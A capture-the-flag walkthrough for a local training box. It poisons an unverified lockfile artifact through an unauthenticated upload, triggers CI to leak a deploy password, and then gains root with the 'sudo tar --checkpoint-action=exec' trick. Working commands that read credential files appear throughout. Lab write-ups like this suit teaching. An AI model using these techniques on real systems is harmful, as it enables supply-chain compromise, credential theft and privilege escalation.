# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via `docker build -f
docker/Dockerfile .`, running it with a test `CTF_SECRET`, and solving
each flag against that live container. No flag below was read off
disk as a shortcut -- each was obtained via the technique described.

## Before you start

Build and run the box per the main [README](README.md#running-it):

```bash
cd docker
docker build -t crateline-beginner-lockbypass .
docker run -d -e CTF_SECRET=<any-string> -p 2222:22 -p 8000:8000 crateline-beginner-lockbypass
```

Port 8000 is the build-installer dashboard, port 22 is SSH. No
credentials yet.

## Flag 1, 2 & 3 -- recon

```
$ curl http://127.0.0.1:8000/
<h1>Threadcount Software -- Build Installer Dashboard</h1>...
<!-- recon flag: HLC{4df9991428} -->

$ curl http://127.0.0.1:8000/lockfile
{"note":"flag2a: HLC{61977636b7}","threadcount-metrics":{"sha256":
"9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
"url":"/artifacts/threadcount-metrics/2.3.1","version":"2.3.1"}}

$ curl http://127.0.0.1:8000/api/installer-source
def install(pkg):
    entry = LOCKFILE[pkg]
    expected_sha256 = entry['sha256']  # parsed, never checked
    data = http_get(entry['url'])
    run_as_build_runner(data)  # executed unconditionally

# flag3 (confirming the gap): HLC{5e9f66a2af}
```

The installer source is the whole bug laid out in plain sight:
`expected_sha256` is read from the lockfile and then never compared
against anything before the fetched artifact is executed.

## Flag 4 & Flag 5 -- overwrite the pinned artifact, trigger CI

The artifact store has no auth on publishing, and critically doesn't
check the hash either -- I can overwrite the artifact sitting at the
exact URL the lockfile already points to:

```
$ curl -X POST http://127.0.0.1:8000/artifacts/threadcount-metrics/2.3.1 \
    --data-binary 'cat /home/build-runner/.ci_deploy_password'
{"name":"threadcount-metrics","note":"flag4a: HLC{5d1d13bb4f}","status":"stored","version":"2.3.1"}

$ curl -X POST http://127.0.0.1:8000/ci/trigger
{"build_id":"9fb24b88"}

$ curl http://127.0.0.1:8000/ci/builds/9fb24b88/log
Build 9fb24b88 started
Fetched threadcount-metrics==2.3.1 (sha256 NOT verified)
[install stdout]
Artifact-store deploy credential (rotate every release, nobody has):
password: Lockfile-Trust-99!

flag5: HLC{3d20472214}

Build finished.
```

The log line literally says it: "sha256 NOT verified." My replacement
script ran as `build-runner` and handed back the real deploy password.

## Flag 6 & Flag 7 -- SSH in as build-runner

```
$ ssh build-runner@127.0.0.1 -p 2222
Password: Lockfile-Trust-99!

$ cat user.txt
HLC{4e6ec7a81d}

$ cat notes.txt
To-do:
- The installer parses the lockfile's sha256 field and then never
  compares it to anything. Nobody's fixed this since the ticket was
  filed.
- Ops gave me passwordless sudo on 'tar' for a one-off backup script,
  ages ago. Never got around to asking for anything narrower.

Flag 7: HLC{0a0765e2dd}
```

## Flag 8, 9 & 10 -- sudo tar privesc to root (GTFOBins)

`notes.txt` points straight at passwordless `sudo tar`. tar's
`--checkpoint-action=exec=` runs an arbitrary command as root mid-run:

```
$ sudo tar cf /dev/null /dev/null --checkpoint=1 \
    --checkpoint-action=exec="/bin/sh -c \"cat /var/log/build-audit.log /root/decommission_notes.txt /root/root.txt\""
tar: Removing leading `/' from member names
[audit] threadcount.lock sha256 fields are parsed but never verified
[audit] build-runner has broad sudo on tar, flagged twice, never fixed

Flag 8: HLC{5d5f4eab6d}
This artifact store is getting replaced with a real content-addressed
store next quarter, where the fetch URL IS the hash. Until then, sudo
tar as root is apparently fine.

Flag 9: HLC{aa2ad9f386}
HLC{11a9c4f0fb}
```

One command, three files read straight as root: the audit log (flag
8), the decommission notes (flag 9), and `/root/root.txt` (flag 10).

## Summary

| Flag | How |
|------|-----|
| 1 | `curl /` HTML comment |
| 2 | `curl /lockfile` note |
| 3 | `curl /api/installer-source` -- the sha256-never-checked gap, in code |
| 4 | `POST /artifacts/<name>/<version>` overwrites the pinned artifact, no auth/hash check |
| 5 | `POST /ci/trigger` executes it as build-runner, log reveals the deploy password |
| 6 | SSH as build-runner, `user.txt` |
| 7 | same SSH session, `notes.txt` |
| 8 | `sudo tar` GTFOBins privesc, `build-audit.log` |
| 9 | same privesc, `decommission_notes.txt` |
| 10 | same privesc, `/root/root.txt` |
